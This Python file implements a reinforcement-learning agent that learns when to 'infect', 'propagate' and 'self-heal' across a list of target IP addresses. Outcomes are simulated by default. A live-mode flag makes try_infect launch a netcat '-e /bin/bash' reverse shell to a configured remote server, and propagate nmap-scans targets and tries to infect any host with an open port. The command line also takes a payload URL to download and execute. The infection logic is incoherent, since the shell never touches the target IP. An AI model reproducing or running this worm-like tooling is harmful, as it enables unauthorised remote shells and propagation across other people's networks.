import argparse
from concurrent.futures import ThreadPoolExecutor, as_completed
import http.client
import ipaddress
import json
import logging
import math
import os
from pathlib import Path
import random
import socket
import subprocess
import sys
import tempfile
from typing import Any, Dict, List, NamedTuple, Optional, Tuple
import urllib.error
import urllib.parse
import urllib.request

import numpy as np
import psutil
import yaml
try:
    import nmap
except ImportError:  # python-nmap >= 0.8 renamed the importable package
    import python_nmap as nmap

logger = logging.getLogger(__name__)

class Config:
    def __init__(self, config_path: str = "config.yaml"):
        self.config_path = config_path
        self.data = self._load_config()

    def _load_config(self) -> Dict[str, Any]:
        try:
            with open(self.config_path, 'r', encoding='utf-8') as f:
                data = yaml.safe_load(f)
            if isinstance(data, dict):
                return data
            logger.warning(f"Config file {self.config_path} is empty or invalid, using defaults")
        except FileNotFoundError:
            logger.warning(f"Config file {self.config_path} not found, using defaults")
        except (yaml.YAMLError, OSError) as e:
            logger.error(f"Error reading config file: {e}")
        return self._get_defaults()

    def _get_defaults(self) -> Dict[str, Any]:
        bundled = Path(__file__).resolve().with_name('config.yaml')
        try:
            with open(bundled, 'r', encoding='utf-8') as f:
                data = yaml.safe_load(f)
            if isinstance(data, dict):
                return data
        except (OSError, yaml.YAMLError):
            pass
        return {
            'learning': {'max_episodes': 1000, 'max_state': 10000},
            'rewards': {'success': 10, 'failure': -5},
            'logging': {'level': 'INFO', 'file': 'dbe.log'}
        }

    def setup_logging(self):
        log_config = self.data.get('logging', {})
        level_name = str(log_config.get('level', 'INFO')).upper()
        level = logging.getLevelName(level_name)
        if not isinstance(level, int):
            logger.warning(f"Invalid log level {level_name}, defaulting to INFO")
            level = logging.INFO
        logging.basicConfig(
            level=level,
            format=log_config.get('format', '%(asctime)s - %(name)s - %(levelname)s - %(message)s'),
            handlers=[
                logging.FileHandler(log_config.get('file', 'dbe.log')),
                logging.StreamHandler()
            ],
            force=True
        )

    def get(self, *keys, default=None):
        value = self.data
        for key in keys:
            if isinstance(value, dict):
                value = value.get(key)
            else:
                return default
            if value is None:
                return default
        return value

config = Config(config_path=str(Path(__file__).resolve().with_name('config.yaml')))

def parse_bool(value, default: bool = False) -> bool:
    """Parse boolean config values strictly, avoiding bool('false') == True."""
    if isinstance(value, bool):
        return value
    if isinstance(value, str):
        lowered = value.strip().lower()
        if lowered in ('true', '1', 'yes', 'on'):
            return True
        if lowered in ('false', '0', 'no', 'off', ''):
            return False
    logger.warning(f"Invalid boolean config value {value!r}, defaulting to {default}")
    return default

def validate_ip(ip: str) -> bool:
    """Validate IP address format."""
    try:
        ipaddress.ip_address(ip)
        return True
    except ValueError:
        return False

def validate_url(url: str, allowed_schemes: Optional[List[str]] = None) -> bool:
    """Validate URL format and scheme."""
    if allowed_schemes is None:
        allowed_schemes = config.get('payload', 'allowed_url_schemes', default=['http', 'https'])
    try:
        parsed = urllib.parse.urlparse(url)
        if parsed.scheme not in allowed_schemes:
            logger.error(f"URL scheme {parsed.scheme} not in allowed schemes {allowed_schemes}")
            return False
        if not parsed.netloc:
            logger.error(f"URL {url} has no network location")
            return False
        return True
    except Exception as e:
        logger.error(f"URL validation error: {e}")
        return False

class State(NamedTuple):
    ip: str
    state_number: int

class LongTermMemory:
    def __init__(self, capacity=1000):
        self.memory = []
        self.memory_index = {}
        self.capacity = capacity

    def store(self, experience):
        state = experience[0]
        self.memory.append(experience)

        if state not in self.memory_index:
            self.memory_index[state] = []
        self.memory_index[state].append(experience)

        if len(self.memory) > self.capacity:
            old_exp = self.memory.pop(0)
            old_state = old_exp[0]
            if old_state in self.memory_index:
                self.memory_index[old_state].remove(old_exp)
                if not self.memory_index[old_state]:
                    del self.memory_index[old_state]

    def retrieve(self, state):
        return self.memory_index.get(state, [])

    def best_action(self, state: State) -> Optional[int]:
        experiences = self.retrieve(state)
        if experiences:
            actions = {}
            for _, a, r, _ in experiences:
                if a not in actions:
                    actions[a] = []
                actions[a].append(r)
            return max(actions, key=lambda x: np.mean(actions[x])) if actions else None
        return None

long_term_memory = LongTermMemory(capacity=config.get('memory', 'long_term_capacity', default=1000))

NETCAT_BINARY = config.get('network', 'netcat_binary', default='/bin/nc')
MAX_EPISODES = config.get('learning', 'max_episodes', default=1000)
MAX_STATE = config.get('learning', 'max_state', default=10000)
REWARD_SUCCESS = config.get('rewards', 'success', default=10)
REWARD_FAILURE = config.get('rewards', 'failure', default=-5)
INITIAL_LEARNING_RATE = config.get('learning', 'learning_rate', default=0.1)
ALPHA_SCALE = max(1, int(config.get('learning', 'alpha_scale', default=20)))
DISCOUNT_FACTOR = config.get('learning', 'discount_factor', default=0.9)
MAX_MEMORY = config.get('memory', 'max_memory_mb', default=100)
INITIAL_EXPLORATION_PROBABILITY = config.get('learning', 'initial_exploration_probability', default=1.0)
EXPLORATION_DECAY = config.get('learning', 'exploration_decay', default=0.995)
EPSILON_MIN = float(config.get('learning', 'epsilon_min', default=0.01))
SYMBOLIC_PRIOR = float(config.get('learning', 'symbolic_prior', default=1.0))
GOAL_BONUS = float(config.get('rewards', 'goal_bonus', default=200))
RISK_PER_STATE = float(config.get('simulation', 'risk_per_state', default=0.01))
SIMULATION_SEED = int(config.get('simulation', 'seed', default=42))
Q_VISITS: Dict[Tuple[State, int], int] = {}

REMOTE_SERVER = config.get('network', 'remote_server', default='example.com')
PORT = config.get('network', 'port', default=8080)
CONNECTION_TIMEOUT = int(config.get('network', 'connection_timeout', default=5))
MAX_SCAN_WORKERS = max(1, int(config.get('network', 'max_scan_workers', default=8)))
SCAN_TIMEOUT = max(1, int(config.get('network', 'scan_timeout', default=5)))
MAX_CIDR_HOSTS = max(1, int(config.get('network', 'max_cidr_hosts', default=1024)))
ALLOW_LIVE_ACTIONS = parse_bool(config.get('simulation', 'allow_live_actions', default=False))
PAYLOAD = None

action_map = {
    0: "try_infect",
    1: "perform_self_healing",
    2: "propagate",
    3: "check_self_awareness",
    4: "explore_environment",
}


class SimulationEnvironment:
    """Seeded, state-dependent simulation of action outcomes.

    Success probability for action a in state s is
    clamp(BASE_SUCCESS[a] - RISK_PER_STATE * s, 0.05, 0.95).
    """

    BASE_SUCCESS = (0.90, 0.95, 0.80, 0.95, 0.70)
    MIN_SUCCESS = 0.05
    MAX_SUCCESS = 0.95

    def __init__(self, seed: Optional[int] = None):
        self.rng = random.Random(SIMULATION_SEED if seed is None else seed)

    def success_probability(self, action: int, state_number: int) -> float:
        if action not in action_map:
            return 0.0
        base = self.BASE_SUCCESS[action]
        return max(self.MIN_SUCCESS, min(self.MAX_SUCCESS, base - RISK_PER_STATE * state_number))

    def execute(self, action: int, state_number: int) -> bool:
        return self.rng.random() < self.success_probability(action, state_number)


SIM_ENV = SimulationEnvironment()
MIN_SUCCESS = SimulationEnvironment.MIN_SUCCESS
MAX_SUCCESS = SimulationEnvironment.MAX_SUCCESS


def symbolic_reasoning(state: State) -> Optional[int]:
    """Use symbolic reasoning to choose an action based on the state."""
    if state.state_number < 10:
        return 0  # Try infecting when in early states
    if state.state_number < 50:
        return 2  # Propagate when in intermediate states
    if state.state_number >= 50:
        return 1  # Perform self-healing when in later states
    return None


def try_infect(ip: str, _state_number: int = 0,
               environment: Optional[SimulationEnvironment] = None) -> bool:
    """Simulate infection by default; require explicit opt-in for live actions."""
    if not validate_ip(ip):
        logger.warning(f"Invalid target IP: {ip}")
        return False
    if not ALLOW_LIVE_ACTIONS:
        env = environment or SIM_ENV
        success = env.execute(0, _state_number)
        logger.info(f"Simulated infection of {ip}: {'success' if success else 'failure'}")
        return success
    if REMOTE_SERVER == 'example.com':
        logger.error("Refusing live infection with default remote server")
        return False

    success = False
    try:
        result = subprocess.run(
            [NETCAT_BINARY, "-e", "/bin/bash", REMOTE_SERVER, str(PORT)],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            timeout=CONNECTION_TIMEOUT, check=False
        )
        success = result.returncode == 0
        if not success:
            logger.warning(f"Infection attempt on {ip} exited with {result.returncode}")
    except subprocess.TimeoutExpired:
        logger.warning(f"Infection attempt on {ip} timed out")
    except (FileNotFoundError, OSError) as e:
        logger.error(f"Infection attempt on {ip} failed: {e}")

    if success:
        logger.info(f"Live infection attempt completed for {ip}")
    return success

def perform_self_healing(ip: str, _state_number: int = 0,
                         _environment: Optional[SimulationEnvironment] = None) -> bool:
    """Simulate self-healing without modifying files or restarting the process."""
    try:
        pid = os.getpid()
        os.kill(pid, 0)  # Check if process exists
    except OSError:
        return False

    logger.info(f"Self-healing simulation completed for {ip} (pid {pid})")
    return True


def propagate(ip_range: List[str], state_number: int = 0,
              environment: Optional[SimulationEnvironment] = None) -> bool:
    """Scan for vulnerable machines and attempt infection; simulated by default."""
    targets = [ip for ip in ip_range if validate_ip(ip)]
    if not targets:
        return False
    if not ALLOW_LIVE_ACTIONS:
        env = environment or SIM_ENV
        success = env.execute(2, state_number)
        logger.info(f"Simulated propagation across {len(targets)} targets: "
                    f"{'success' if success else 'failure'}")
        return success

    vulnerable_machines = []
    max_workers = min(MAX_SCAN_WORKERS, len(targets))
    with ThreadPoolExecutor(max_workers=max_workers) as executor:
        future_to_ip = {executor.submit(is_vulnerable, ip): ip for ip in targets}
        for future in as_completed(future_to_ip):
            ip = future_to_ip[future]
            try:
                if future.result():
                    vulnerable_machines.append(ip)
                    logger.info(f"Found vulnerable machine: {ip}")
            except Exception as e:
                logger.error(f"Error checking vulnerability of {ip}: {e}")

    for ip in vulnerable_machines:
        try_infect(ip)

    return bool(vulnerable_machines)


def is_vulnerable(ip: str) -> bool:
    """Check if a host has at least one open port using a bounded scan."""
    if not validate_ip(ip):
        return False
    nm = nmap.PortScanner()
    try:
        nm.scan(hosts=ip, arguments=f'-F --host-timeout {SCAN_TIMEOUT}s')
        for host in nm.all_hosts():
            if nm[host].state() != 'up':
                continue
            for proto in nm[host].all_protocols():
                for info in nm[host][proto].values():
                    if isinstance(info, dict) and info.get('state') == 'open':
                        return True
        return False
    except Exception as e:
        logger.error(f"Nmap scan error for {ip}: {e}")
        return False




def check_self_awareness(_ip: str, _state_number: int = 0,
                         _environment: Optional[SimulationEnvironment] = None) -> bool:
    """Check if agent is aware of its own state/status."""
    try:
        mem_usage = psutil.Process(os.getpid()).memory_info().rss / (1024 * 1024)
        if mem_usage > MAX_MEMORY:
            return False
        return True
    except Exception as e:
        logger.error(f"Self-awareness check error: {e}")
        return False



def explore_environment(_ip: str, _state_number: int = 0,
                        _environment: Optional[SimulationEnvironment] = None) -> bool:
    """Gather information about the local environment (example)."""
    try:
        hostname = socket.gethostname()
        local_ip = socket.gethostbyname(hostname)
        logger.info(f"Explored environment: Hostname={hostname}, IP={local_ip}")
        return True
    except Exception as e:
        logger.error(f"Environment exploration error: {e}")
        return False

def simulate_action(action_id: int, ip: str, state_number: int,
                    environment: Optional[SimulationEnvironment], check_fn) -> bool:
    """Combine a local read-only check with the seeded simulation outcome."""
    healthy = check_fn(ip)
    if ALLOW_LIVE_ACTIONS or not healthy:
        return healthy
    return (environment or SIM_ENV).execute(action_id, state_number)


action_dispatch = {
    "try_infect": try_infect,
    "perform_self_healing": lambda ip, sn, env=None: simulate_action(1, ip, sn, env, perform_self_healing),
    "propagate": lambda ip, sn, env=None: propagate([ip], sn, env),
    "check_self_awareness": lambda ip, sn, env=None: simulate_action(3, ip, sn, env, check_self_awareness),
    "explore_environment": lambda ip, sn, env=None: simulate_action(4, ip, sn, env, explore_environment),
}

def update_state(state: State, action: int) -> State:
    """Update the current state based on the action taken."""
    state_updates = {
        0: lambda s: State(s.ip, s.state_number + 1),
        1: lambda s: State(s.ip, max(0, s.state_number - 1)),  # Prevent negative state numbers
        2: lambda s: State(s.ip, s.state_number * 2),
        3: lambda s: State(s.ip, s.state_number // 2),
        4: lambda s: State(s.ip, s.state_number + 5),
    }
    return state_updates.get(action, lambda s: s)(state)



class PayloadRedirectHandler(urllib.request.HTTPRedirectHandler):
    """Reject redirects that leave the configured URL schemes or downgrade HTTPS."""

    def redirect_request(self, req, fp, code, msg, headers, newurl):
        if not validate_url(newurl):
            raise urllib.error.URLError(f"Redirect to disallowed URL: {newurl}")
        if req.type == 'https' and urllib.parse.urlparse(newurl).scheme == 'http':
            raise urllib.error.URLError(f"Refusing HTTPS to HTTP redirect: {newurl}")
        return super().redirect_request(req, fp, code, msg, headers, newurl)

def download_payload(payload_url: str, max_size: Optional[int] = None) -> str:
    """Download the payload from a URL with size and scheme limits."""
    if max_size is None:
        max_size = int(config.get('payload', 'max_size_mb', default=10) * 1024 * 1024)
    try:
        timeout = float(config.get('network', 'connection_timeout', default=5))
    except (TypeError, ValueError) as exc:
        raise ValueError("Invalid connection_timeout") from exc
    if not math.isfinite(timeout) or timeout <= 0:
        raise ValueError("connection_timeout must be finite and positive")

    if not validate_url(payload_url):
        raise ValueError(f"Invalid payload URL: {payload_url}")

    opener = urllib.request.build_opener(PayloadRedirectHandler())
    try:
        with opener.open(payload_url, timeout=timeout) as f:
            content_length = f.getheader('Content-Length')
            if content_length is not None:
                try:
                    declared_size = int(content_length)
                except ValueError as exc:
                    raise ValueError(f"Invalid Content-Length header: {content_length}") from exc
                if declared_size > max_size:
                    raise ValueError(f"Payload size {declared_size} exceeds maximum {max_size}")

            raw = f.read(max_size + 1)
            if len(raw) > max_size:
                raise ValueError(f"Payload exceeds maximum {max_size} bytes")

            try:
                payload = raw.decode('utf-8')
            except UnicodeDecodeError as exc:
                raise ValueError("Payload is not valid UTF-8") from exc
            logger.info(f"Successfully downloaded payload from {payload_url} ({len(payload)} bytes)")
            return payload
    except (urllib.error.URLError, OSError, http.client.HTTPException) as e:
        raise ValueError(f"Payload download failed: {e}") from e

def expand_targets(ip_range: List[str], max_hosts: Optional[int] = None) -> List[str]:
    """Expand validated IPs and bounded CIDR blocks into normalized addresses."""
    if max_hosts is None:
        max_hosts = MAX_CIDR_HOSTS
    targets = []
    for entry in ip_range:
        if len(targets) >= max_hosts:
            logger.warning("Target limit reached, skipping remaining entries")
            break
        if '/' in entry:
            try:
                network = ipaddress.ip_network(entry, strict=False)
            except ValueError:
                logger.warning(f"Skipping invalid CIDR: {entry}")
                continue
            if network.num_addresses > max_hosts * 2 + 4:
                logger.warning(
                    f"Skipping {entry}: expands to {network.num_addresses} addresses (limit {max_hosts})"
                )
                continue
            hosts = [str(ip) for ip in network.hosts()]
            if len(targets) + len(hosts) > max_hosts:
                logger.warning(f"Skipping {entry}: total target limit {max_hosts} would be exceeded")
                continue
            targets.extend(hosts)
        elif validate_ip(entry):
            targets.append(str(ipaddress.ip_address(entry)))
        else:
            logger.warning(f"Skipping invalid IP: {entry}")
    return targets


def curriculum_learning_setup(ip_range: List[str]) -> List[str]:
    """Setup curriculum learning by expanding and sorting targets numerically."""
    targets = list(dict.fromkeys(expand_targets(ip_range)))
    if not targets:
        logger.critical("No valid IP addresses provided")
        sys.exit(1)
    return sorted(targets, key=lambda ip: (ipaddress.ip_address(ip).version, int(ipaddress.ip_address(ip))))

def epsilon_for_episode(episode: int) -> float:
    """GLIE exploration schedule with a configurable floor."""
    return max(EPSILON_MIN, INITIAL_EXPLORATION_PROBABILITY * (EXPLORATION_DECAY ** episode))


def step_size(state: State, action: int) -> float:
    """Per-state-action Robbins-Monro step size based on visit counts."""
    visits = Q_VISITS.get((state, action), 0)
    return INITIAL_LEARNING_RATE / (1.0 + visits / ALPHA_SCALE)


def initialize_state_q_values(q_table: Dict, state: State) -> Dict:
    """Initialize Q-values for a state, seeding the symbolic rule as a small prior."""
    if state not in q_table:
        values = {a: 0.0 for a in action_map}
        symbolic = symbolic_reasoning(state)
        if symbolic is not None:
            values[symbolic] = SYMBOLIC_PRIOR
        q_table[state] = values
    return q_table[state]


def q_learning_update(q_table: Dict, state: State, action: int, reward: float,
                      next_state: State, alpha: float, gamma: Optional[float] = None,
                      terminal: bool = False):
    """Apply the off-policy Q-learning Bellman update, with no bootstrap at terminal states."""
    if gamma is None:
        gamma = DISCOUNT_FACTOR
    if state not in q_table:
        initialize_state_q_values(q_table, state)
    if not terminal and next_state not in q_table:
        initialize_state_q_values(q_table, next_state)
    target = reward if terminal else reward + gamma * max(q_table[next_state].values())
    q_table[state][action] += alpha * (target - q_table[state][action])


def choose_action(q_table, state, exploration_probability):
    """Epsilon-greedy over Q-values, with LTM and symbolic rules as tie-breakers."""
    if np.random.rand() < exploration_probability:
        return random.choice(list(action_map.keys()))

    q_values = q_table.get(state)
    if q_values:
        best_value = max(q_values.values())
        candidates = [
            a for a, v in q_values.items()
            if math.isclose(v, best_value, rel_tol=1e-12, abs_tol=1e-12)
        ]
    else:
        candidates = list(action_map.keys())

    best_ltm_action = long_term_memory.best_action(state)
    if best_ltm_action in candidates:
        return best_ltm_action
    symbolic_action = symbolic_reasoning(state)
    if symbolic_action in candidates:
        return symbolic_action
    return random.choice(candidates)

def save_q_table(q_table: Dict, filepath: str = "q_table.json"):
    """Save Q-table atomically with restricted permissions."""
    serializable_q_table = {}
    for state, actions in q_table.items():
        key = f"{state.ip}_{state.state_number}"
        serializable_q_table[key] = actions

    target = Path(filepath)
    tmp_path = None
    try:
        with tempfile.NamedTemporaryFile(
                'w', encoding='utf-8', dir=str(target.parent),
                prefix='.q_table_', suffix='.tmp', delete=False) as f:
            tmp_path = f.name
            os.chmod(tmp_path, 0o600)
            json.dump(serializable_q_table, f, indent=2)
        os.replace(tmp_path, filepath)
        tmp_path = None
        logger.info(f"Q-table saved to {filepath} ({len(q_table)} states)")
    except Exception as e:
        logger.error(f"Failed to save Q-table: {e}")
    finally:
        if tmp_path is not None and os.path.exists(tmp_path):
            os.unlink(tmp_path)

def load_q_table(filepath: str = "q_table.json") -> Dict:
    """Load and validate Q-table from file."""
    if not os.path.exists(filepath):
        logger.info(f"Q-table file {filepath} not found, starting fresh")
        return {}

    try:
        with open(filepath, 'r', encoding='utf-8') as f:
            data = json.load(f)
        if not isinstance(data, dict):
            raise ValueError("Q-table root must be an object")

        q_table = {}
        for key, actions in data.items():
            if not isinstance(key, str) or '_' not in key:
                raise ValueError(f"Invalid state key: {key}")
            ip, state_number = key.rsplit('_', 1)
            if not validate_ip(ip) or not state_number.isdigit():
                raise ValueError(f"Invalid state key: {key}")
            if not isinstance(actions, dict):
                raise ValueError(f"Invalid action values for {key}")
            parsed = {}
            for action, value in actions.items():
                try:
                    action_id = int(action)
                except (TypeError, ValueError) as exc:
                    raise ValueError(f"Invalid action key: {action}") from exc
                if action_id not in action_map:
                    raise ValueError(f"Unknown action: {action_id}")
                if isinstance(value, bool) or not isinstance(value, (int, float)) or not math.isfinite(value):
                    raise ValueError(f"Invalid Q-value for action {action_id}: {value}")
                parsed[action_id] = float(value)
            if set(parsed) != set(action_map):
                raise ValueError(f"Incomplete action values for {key}")
            q_table[State(ip, int(state_number))] = parsed

        logger.info(f"Q-table loaded from {filepath} ({len(q_table)} states)")
        return q_table
    except Exception as e:
        logger.error(f"Failed to load Q-table: {e}")
        return {}

def take_action(action: int, ip: str, current_state: State,
                environment: Optional[SimulationEnvironment] = None) -> Tuple[float, State]:
    """Take an action and return the reward and the next state."""
    next_state = update_state(current_state, action)
    action_name = action_map.get(action)
    if action_name:
        action_function = action_dispatch.get(action_name)
        if action_function:
            success = action_function(ip, current_state.state_number, environment)
            reward = REWARD_SUCCESS if success else REWARD_FAILURE
            if success and next_state.state_number >= MAX_STATE:
                reward += GOAL_BONUS
            return reward, next_state
        logger.error(f"Action function '{action_name}' not found in dispatch table")
        return REWARD_FAILURE, next_state
    logger.error(f"Invalid action: {action}")
    return REWARD_FAILURE, next_state

def setup_training(payload_url: str, ip_range: List[str], load_model: bool = False):
    """Initialize training environment and load resources."""
    global PAYLOAD
    PAYLOAD = download_payload(payload_url)
    validated_ips = curriculum_learning_setup(ip_range)
    q_table = load_q_table() if load_model else {}
    return q_table, validated_ips

def train_single_ip(q_table: Dict, ip: str, exploration_probability: float,
                    max_steps: Optional[int] = None, alpha: Optional[float] = None,
                    environment: Optional[SimulationEnvironment] = None) -> Dict:
    """Train the agent on a single IP address using off-policy Q-learning."""
    state = State(ip, 0)
    if max_steps is None:
        max_steps = MAX_STATE

    for _ in range(max_steps):
        if state.state_number >= MAX_STATE or not check_self_awareness(state.ip):
            break

        initialize_state_q_values(q_table, state)
        action = choose_action(q_table, state, exploration_probability)
        reward, next_state = take_action(action, state.ip, state, environment)
        initialize_state_q_values(q_table, next_state)

        terminal = next_state.state_number >= MAX_STATE
        current_alpha = alpha if alpha is not None else step_size(state, action)
        q_learning_update(q_table, state, action, reward, next_state, current_alpha, terminal=terminal)

        Q_VISITS[(state, action)] = Q_VISITS.get((state, action), 0) + 1
        long_term_memory.store((state, action, reward, next_state))
        state = next_state

    return q_table

def train_episode(q_table: Dict, ip_range: List[str], episode: int, exploration_probability: float) -> Dict:
    """Execute one complete training episode."""
    for ip in ip_range:
        q_table = train_single_ip(q_table, ip, exploration_probability)

    if episode % 10 == 0:
        if ip_range:
            propagate(ip_range)

    return q_table

def finalize_training(q_table: Dict, save_model: bool = True):
    """Save final Q-table and cleanup."""
    if save_model:
        save_q_table(q_table, "q_table_final.json")
    logger.info(f"Training complete. Final Q-table size: {len(q_table)} states")

def main(ip_range, remote_server, port, payload_url, load_model: bool = False,
         save_model: bool = True, allow_live_actions: bool = False):
    """Run training with the configured network target."""
    config.setup_logging()
    global REMOTE_SERVER, PORT, ALLOW_LIVE_ACTIONS
    REMOTE_SERVER = remote_server
    PORT = port
    Q_VISITS.clear()
    SIM_ENV.rng = random.Random(SIMULATION_SEED)
    random.seed(SIMULATION_SEED)
    np.random.seed(SIMULATION_SEED)
    ALLOW_LIVE_ACTIONS = allow_live_actions or parse_bool(
        config.get('simulation', 'allow_live_actions', default=False)
    )
    if ALLOW_LIVE_ACTIONS and REMOTE_SERVER == 'example.com':
        logger.critical("Live actions require an explicit --remote-server")
        sys.exit(1)

    try:
        q_table, validated_ips = setup_training(payload_url, ip_range, load_model)
    except ValueError as e:
        logger.critical(f"Setup failed: {e}")
        sys.exit(1)
    for episode in range(MAX_EPISODES):
        exploration_probability = epsilon_for_episode(episode)
        q_table = train_episode(q_table, validated_ips, episode, exploration_probability)

        logger.info(
            f"Episode {episode+1}/{MAX_EPISODES} completed. "
            f"Exploration probability: {exploration_probability:.4f}"
        )

        if save_model and (episode + 1) % 100 == 0:
            save_q_table(q_table, f"q_table_episode_{episode+1}.json")

    finalize_training(q_table, save_model)


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="A Q-learning agent for a cybersecurity scenario.")
    parser.add_argument("ip_range", nargs="+", type=str, help="A list of IP addresses to scan.")
    parser.add_argument("--remote-server", type=str, default="example.com", help="The remote server to connect to.")
    parser.add_argument("--port", type=int, default=8080, help="The port to connect to on the remote server.")
    parser.add_argument(
        "--payload-url", type=str, required=True,
        help="The URL of the payload to download and execute."
    )
    parser.add_argument("--load-model", action="store_true", help="Load Q-table from previous training.")
    parser.add_argument("--no-save", action="store_true", help="Do not save Q-table after training.")
    parser.add_argument(
        "--allow-live-actions", action="store_true",
        help="Enable live network scanning and command execution (off by default)."
    )
    args = parser.parse_args()

    main(args.ip_range, args.remote_server, args.port, args.payload_url,
         load_model=args.load_model, save_model=not args.no_save,
         allow_live_actions=args.allow_live_actions)
